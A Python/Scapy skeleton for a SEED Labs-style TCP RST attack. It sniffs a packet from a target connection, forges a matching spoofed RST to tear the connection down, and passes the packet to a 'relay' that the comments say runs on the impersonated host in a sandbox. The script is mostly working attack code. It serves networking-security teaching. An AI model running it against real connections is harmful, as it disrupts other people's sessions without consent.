#!/usr/bin/env python3
"""
TCP RST Attack - Scapy skeleton (SEED Labs Task 2/3, adapted).
Sniff one live packet of the target connection, then spoof a RST that
matches its seq/ack/ports so the server (or client) tears down the stream.
Fill in every @@@@ yourself.
"""
import socket
from scapy.all import IP, TCP, sniff, raw

TARGET_PORT = @@@@          # the telnet/ssh/radio-stream port you targeted

# No iface= is passed to sniff(): this machine has a single network
# interface, and hardcoding its name (e.g. "eth0") breaks as soon as the
# real interface is named something else (ens4, enp0s3, ...), which is
# exactly why captures were coming back empty. Scapy picks the right
# interface itself from the routing table. If you ever need the name
# directly, run `ip -brief link` and ignore `lo`.

# inject(): this sandbox's virtual network silently drops any packet whose
# source IP isn't this machine's own real address, so send()-ing your
# finished packet directly from here would just vanish - no error, no
# effect. inject() instead hands the exact bytes of your finished packet
# to a small relay already running on whichever host you're impersonating
# (found straight from the packet's own spoofed source field - that's
# exactly who needs to send it), which sends it from there, where that
# source address is genuinely real. You still build the entire packet
# yourself; this only replaces the very last step.
RELAY_PORT = 7879

def inject(pkt):
    relay_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay_sock.sendto(raw(pkt), (pkt[IP].src, RELAY_PORT))

print(f"Sniffing one packet on port {TARGET_PORT} to learn seq/ack/ports...")
pkt = sniff(filter=f"tcp and port {TARGET_PORT}", count=1)[0]

ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)
tcp = TCP(
    sport=pkt[TCP].dport,
    dport=pkt[TCP].sport,
    flags="R",
    seq=pkt[TCP].ack,
    ack=0,
)
inject(ip / tcp)
print("RST sent. The connection should now be torn down.")
